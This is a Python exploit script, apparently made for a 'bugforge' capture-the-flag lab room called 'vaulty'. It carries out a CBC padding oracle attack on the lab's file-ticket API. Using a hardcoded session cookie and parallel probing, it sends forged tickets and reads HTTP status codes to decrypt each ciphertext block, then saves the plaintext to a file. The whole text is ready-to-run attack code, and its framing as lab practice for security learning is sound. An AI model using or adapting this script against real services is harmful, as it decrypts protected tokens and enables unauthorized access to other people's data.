# script by deepseek for bugforge room vaulty.
# youtube video walk through: https://youtu.be/tkxKUMlRBHg


import base64, urllib.request, urllib.error, os, json, sys, time
from urllib.parse import urlparse, parse_qs
from concurrent.futures import ThreadPoolExecutor
BASE="https://lab-1797142264301-vrmuzb.labs-app.bugforge.io"
COOKIE="vaultly_session=hv9Oo68S6tnf_EwZYJLlaatcOFYDkO67"
class NoRedir(urllib.request.HTTPRedirectHandler):
    def redirect_request(self,*a,**k): return None
def raw_req(url):
    for attempt in range(4):
        r=urllib.request.Request(BASE+url, headers={"Cookie":COOKIE})
        try:
            x=urllib.request.build_opener(NoRedir).open(r, timeout=20); return x.status, x.read()
        except urllib.error.HTTPError as e: return e.code, e.read()
        except Exception as ex:
            time.sleep(0.3)
    return 0,b""
def b64d(s): return bytearray(base64.urlsafe_b64decode(s+"="*(-len(s)%4)))
def b64e(b): return base64.urlsafe_b64encode(bytes(b)).decode().rstrip("=")
def get_ticket(fid):
    r=urllib.request.Request(BASE+f"/api/files/{fid}",headers={"Cookie":COOKIE})
    try: urllib.request.build_opener(NoRedir).open(r)
    except urllib.error.HTTPError as e: hh=dict(e.headers)
    return parse_qs(urlparse(hh["Location"]).query)["ticket"][0]
# oracle: is padding valid for last block X with preceding controlled block Y?
def pad_valid(Y, X):
    full = bytearray(48) + bytearray(Y) + bytearray(X)
    s,bd = raw_req("/api/storage/objects?ticket="+b64e(full))
    return s!=401  # 400 (or 200) == padding valid

def recover_D(X, tag=""):
    D=[0]*16
    for j in range(15,-1,-1):
        pad=16-j
        base=bytearray(16)
        for k in range(j+1,16): base[k]=D[k]^pad
        # search guesses in parallel batches
        found=None
        g=0
        while g<256 and found is None:
            batch=list(range(g,min(g+64,256)))
            def probe(guess):
                Y=bytearray(base); Y[j]=guess
                return guess, pad_valid(Y,X)
            with ThreadPoolExecutor(max_workers=64) as ex:
                res=list(ex.map(probe,batch))
            cands=[guess for guess,ok in res if ok]
            if cands:
                # disambiguate
                if j>0:
                    # pad length should be exactly 'pad'; byte j-1 is data, flipping keeps valid
                    good=[]
                    for guess in cands:
                        Y=bytearray(base); Y[j]=guess; Y[j-1]^=0xAA
                        if pad_valid(Y,X): good.append(guess)
                    found = (good[0] if good else cands[0])
                else:
                    # pad=16: all 16 bytes are padding; flipping any earlier byte invalid
                    good=[]
                    for guess in cands:
                        Y=bytearray(base); Y[j]=guess; Y[0]^=0xAA
                        # for pad16, changing any byte (including 0) breaks -> invalid
                        # but for shorter valid pad (e.g. last byte only), byte0 is data -> stays valid
                        if not pad_valid(Y,X): good.append(guess)
                    found = (good[0] if good else cands[0])
            g+=32
        D[j]=found^pad
        print(f"  {tag} j={j:2d} pad={pad:2d} g={found} D[{j}]={D[j]:02x}",flush=True)
    return bytes(D)

if __name__=="__main__":
    fid=int(sys.argv[1]) if len(sys.argv)>1 else 1
    t=get_ticket(fid); raw=b64d(t)
    print("ticket len",len(raw),raw.hex(),flush=True)
    IV=raw[0:16]; blocks=[raw[16:32],raw[32:48],raw[48:64],raw[64:80]]
    out={}
    for idx,C in enumerate(blocks):
        print(f"block {idx} recover D...",flush=True)
        D=recover_D(C, f"b{idx}")
        prev = IV if idx==0 else blocks[idx-1]
        P=bytes(a^b for a,b in zip(D,prev))
        out[idx]={"C":C.hex(),"D":D.hex(),"P":P.hex(),"Pascii":''.join(chr(c) if 32<=c<127 else '.' for c in P)}
        print(f"block {idx} D={D.hex()} P={P.hex()} ascii={out[idx]['Pascii']}",flush=True)
        json.dump(out,open("decrypt.json","w"),indent=1)
    print("DONE",flush=True)
